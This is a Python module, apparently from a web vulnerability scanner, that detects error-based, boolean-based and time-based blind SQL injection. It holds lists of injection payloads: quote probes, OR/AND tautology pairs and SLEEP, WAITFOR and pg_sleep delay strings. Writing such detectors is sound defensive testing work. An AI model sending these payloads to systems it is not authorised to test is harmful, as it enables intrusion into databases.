"""SQL injection detection: error-based, boolean-based and time-based blind."""

from __future__ import annotations

import difflib

from ..core.findings import Confidence, Finding, Severity
from ..core.session import ScanContext
from ..core.target import InjectionPoint
from ..payloads.signatures import match_sql_error
from .base import BaseModule, register

REFERENCES = [
    "https://owasp.org/www-community/attacks/SQL_Injection",
    "https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html",
]
REMEDIATION = (
    "Use parameterized queries / prepared statements, never string concatenation. "
    "Apply least-privilege DB accounts and validate/allow-list inputs."
)

# Error-based probes: break out of a string/numeric context.
ERROR_PROBES = ["'", '"', "')", "'))", "`", "\\"]

# Boolean pairs: (true_condition, false_condition). Both string and numeric forms.
BOOLEAN_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2"),
    ("' OR '1'='1' -- -", "' OR '1'='2' -- -"),
    ('" AND "1"="1', '" AND "1"="2'),
    (" AND 1=1", " AND 1=2"),
    (" OR 1=1 -- -", " AND 1=2 -- -"),
]

# Time-based payloads. {d} is substituted with the delay in seconds.
TIME_TEMPLATES = [
    "' AND SLEEP({d}) -- -",
    "' OR SLEEP({d}) -- -",
    '" AND SLEEP({d}) -- -',
    " AND SLEEP({d})",
    "'; WAITFOR DELAY '0:0:{d}' -- -",
    "' AND pg_sleep({d}) -- -",
    "';SELECT pg_sleep({d}) -- -",
    "' AND 1=(SELECT 1 FROM PG_SLEEP({d})) -- -",
    "' RLIKE SLEEP({d}) -- -",
]


def _similar(a: str, b: str) -> float:
    if not a and not b:
        return 1.0
    return difflib.SequenceMatcher(None, a, b).ratio()


@register
class SqlInjection(BaseModule):
    name = "sqli"
    title = "SQL Injection"

    async def check_point(self, ctx: ScanContext, point: InjectionPoint) -> None:
        # Baseline request with the original value.
        base_resp = await self._send(ctx, point, point.original_value or "1")
        if not base_resp.ok:
            return

        if await self._error_based(ctx, point, base_resp.text):
            return  # already strong evidence; skip noisier checks on this point
        if await self._boolean_based(ctx, point, base_resp):
            return
        await self._time_based(ctx, point)

    async def _send(self, ctx, point, value, *, append=False):
        url, params, data = point.mutate(value, append=append)
        method = point.method
        return await ctx.client.request(method, url, params=params or None, data=data or None)

    # --- error based ----------------------------------------------------------
    async def _error_based(self, ctx, point, baseline_text: str) -> bool:
        baseline_err = match_sql_error(baseline_text)
        for probe in ERROR_PROBES:
            resp = await self._send(ctx, point, probe, append=True)
            if not resp.ok:
                continue
            hit = match_sql_error(resp.text)
            # Only report if the error appears *after* injection (not in baseline).
            if hit and not baseline_err:
                dbms, evidence = hit
                ctx.add_finding(
                    Finding(
                        module=self.name,
                        name=f"SQL injection (error-based, {dbms})",
                        severity=Severity.CRITICAL,
                        confidence=Confidence.FIRM,
                        url=point.base_url,
                        parameter=point.param,
                        method=point.method,
                        payload=probe,
                        evidence=evidence[:300],
                        description=(
                            f"Appending {probe!r} to parameter {point.param!r} triggered a "
                            f"{dbms} database error, indicating the value reaches a SQL query "
                            "without proper parameterization."
                        ),
                        remediation=REMEDIATION,
                        references=REFERENCES,
                    )
                )
                return True
        return False

    # --- boolean based --------------------------------------------------------
    async def _boolean_based(self, ctx, point, base_resp) -> bool:
        for true_p, false_p in BOOLEAN_PAIRS:
            true_resp = await self._send(ctx, point, true_p, append=True)
            false_resp = await self._send(ctx, point, false_p, append=True)
            if not (true_resp.ok and false_resp.ok):
                continue
            if true_resp.status != base_resp.status:
                continue

            sim_true = _similar(base_resp.text, true_resp.text)
            sim_false = _similar(base_resp.text, false_resp.text)
            sim_tf = _similar(true_resp.text, false_resp.text)

            # TRUE page resembles baseline, FALSE page clearly diverges.
            if sim_true > 0.95 and sim_tf < 0.90 and sim_false < sim_true:
                ctx.add_finding(
                    Finding(
                        module=self.name,
                        name="SQL injection (boolean-based blind)",
                        severity=Severity.CRITICAL,
                        confidence=Confidence.FIRM,
                        url=point.base_url,
                        parameter=point.param,
                        method=point.method,
                        payload=f"TRUE={true_p!r} FALSE={false_p!r}",
                        evidence=(
                            f"similarity(base,true)={sim_true:.3f} "
                            f"similarity(base,false)={sim_false:.3f} "
                            f"similarity(true,false)={sim_tf:.3f}"
                        ),
                        description=(
                            "The response differs consistently between a logically TRUE and "
                            "FALSE injected condition, a strong signal of boolean-based blind "
                            "SQL injection."
                        ),
                        remediation=REMEDIATION,
                        references=REFERENCES,
                    )
                )
                return True
        return False

    # --- time based -----------------------------------------------------------
    async def _time_based(self, ctx, point) -> bool:
        # Establish a latency baseline over a couple of plain requests.
        baseline = await self._send(ctx, point, point.original_value or "1")
        if not baseline.ok:
            return False
        base_time = baseline.elapsed

        delay = 5
        for template in TIME_TEMPLATES:
            payload = template.format(d=delay)
            resp = await self._send(ctx, point, payload, append=True)
            if not resp.ok:
                continue
            # First hit must be clearly delayed.
            if resp.elapsed < base_time + delay * 0.6:
                continue
            # Confirm with a different delay to rule out random latency.
            confirm_delay = 2
            confirm = await self._send(
                ctx, point, template.format(d=confirm_delay), append=True
            )
            if not confirm.ok:
                continue
            if base_time + confirm_delay * 0.6 <= confirm.elapsed < base_time + delay * 0.6:
                ctx.add_finding(
                    Finding(
                        module=self.name,
                        name="SQL injection (time-based blind)",
                        severity=Severity.CRITICAL,
                        confidence=Confidence.CONFIRMED,
                        url=point.base_url,
                        parameter=point.param,
                        method=point.method,
                        payload=payload,
                        evidence=(
                            f"baseline={base_time:.2f}s "
                            f"delay({delay}s)->{resp.elapsed:.2f}s "
                            f"delay({confirm_delay}s)->{confirm.elapsed:.2f}s"
                        ),
                        description=(
                            "The response time scales with an injected SQL time-delay function, "
                            "confirming time-based blind SQL injection."
                        ),
                        remediation=REMEDIATION,
                        references=REFERENCES,
                    )
                )
                return True
        return False
